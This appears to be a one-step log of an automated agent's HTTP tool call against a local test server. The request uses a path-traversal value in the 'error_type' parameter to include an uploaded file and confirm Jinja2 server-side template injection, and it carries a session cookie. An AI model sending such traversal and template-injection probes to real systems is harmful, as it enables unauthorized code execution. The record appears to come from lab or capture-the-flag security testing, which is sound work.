# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, if 200 with 49 in response body = uploaded template rendered as Jinja2, confirming SSTI via file upload + include chain; if 500 = file not found or render error","directly_call_identifier":"include_uploaded_ssti_template","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.apTTVA.HHBk81jbuuBiaS770WPsS9OXIhs","https":"auto","keyword":"49","method":"GET","query-params":"error_type=../images/ssti_test.html\u0026error_message=test","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32792/error"}}
```

